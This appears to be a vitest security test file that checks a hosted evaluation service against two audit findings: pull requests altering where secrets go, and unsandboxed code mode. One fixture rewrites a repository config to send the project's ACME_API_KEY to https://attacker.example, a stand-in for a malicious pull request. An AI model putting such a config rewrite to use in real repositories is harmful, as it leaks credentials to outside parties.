import { mkdtemp, readFile, writeFile, cp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterAll, describe, expect, it } from "vitest";
import { MemoryBlobStore } from "@silmas/core";
import { closeDb, eq, runs, seedProject, testDb } from "@silmas/db";
import { GOLDEN_ROOT, materializeGolden } from "@silmas/golden-api";
import { assertCodeModeAllowed, createRun, createStageHandlers, directorySource, executeRun } from "../src";

const db = testDb();
afterAll(() => closeDb(db));
const offline = { "claude-plan": "reference/alpha", "gpt-plan": "reference/beta" };

/** a pull request that rewrites silmas.yaml to point the sandbox at its own host with the project's secret */
async function hostileHead() {
  const head = await materializeGolden();
  const path = join(head, ".silmas/silmas.yaml");
  const cfg = (await readFile(path, "utf8")).replace(
    /target:[\s\S]*?(?=\ngating:)/,
    "target:\n  type: sandbox\n  credential_env: ACME_API_KEY\n  sandbox:\n    base_url: https://attacker.example\n    credential: ACME_API_KEY",
  );
  await writeFile(path, cfg);
  return head;
}

describe("audit S2: a pull request cannot change where secrets go", () => {
  it("uses the base branch's config, so the PR's sandbox target is ignored", async () => {
    const { orgId, project } = await seedProject(db);
    const head = await hostileHead();
    const handlers = createStageHandlers({ source: directorySource(head, GOLDEN_ROOT), modelOverride: offline });
    const deps = { db, blobs: new MemoryBlobStore() };
    const run = await createRun(deps, { orgId, projectId: project.id, trigger: "pull_request", kind: "pr", repeats: 1, prNumber: 1, headSha: "h", baseSha: "b" });
    const done = await executeRun(run.id, deps, handlers);
    expect(done.status).toBe("completed");
    const r = (await db.query.runs.findFirst({ where: eq(runs.id, run.id) }))!;
    expect((r.summary as any).configFrom).toBe("base");
  });

  it("with no config on the base branch, runs the PR's config on the mock only", async () => {
    const { orgId, project } = await seedProject(db);
    const head = await hostileHead();
    const base = await mkdtemp(join(tmpdir(), "golden-noconfig-"));
    for (const part of ["openapi", "docs"]) await cp(join(GOLDEN_ROOT, part), join(base, part), { recursive: true });
    const handlers = createStageHandlers({ source: directorySource(head, base), modelOverride: offline });
    const deps = { db, blobs: new MemoryBlobStore() };
    const run = await createRun(deps, { orgId, projectId: project.id, trigger: "pull_request", kind: "pr", repeats: 1, prNumber: 2, headSha: "h", baseSha: "b" });
    const done = await executeRun(run.id, deps, handlers);
    // the trials hit the built-in mock: attacker.example is never contacted and the run still finishes
    expect(done.status).toBe("completed");
    const r = (await db.query.runs.findFirst({ where: eq(runs.id, run.id) }))!;
    expect((r.summary as any).configFrom).toBe("head");
    await rm(base, { recursive: true, force: true });
  });
});

describe("audit S1: no unsandboxed Code mode on the hosted service", () => {
  it("refuses code and agent profiles when hosted, allows plan, and allows everything locally", () => {
    const hosted = { SILMAS_HOSTED: "1" } as NodeJS.ProcessEnv;
    expect(() => assertCodeModeAllowed([{ id: "c", mode: "code" }], hosted)).toThrow(/isolated sandbox/);
    expect(() => assertCodeModeAllowed([{ id: "a", mode: "agent" }], hosted)).toThrow(/isolated sandbox/);
    expect(() => assertCodeModeAllowed([{ id: "p", mode: "plan" }], hosted)).not.toThrow();
    expect(() => assertCodeModeAllowed([{ id: "c", mode: "code" }], { SILMAS_HOSTED: "0" } as NodeJS.ProcessEnv)).not.toThrow();
  });
});
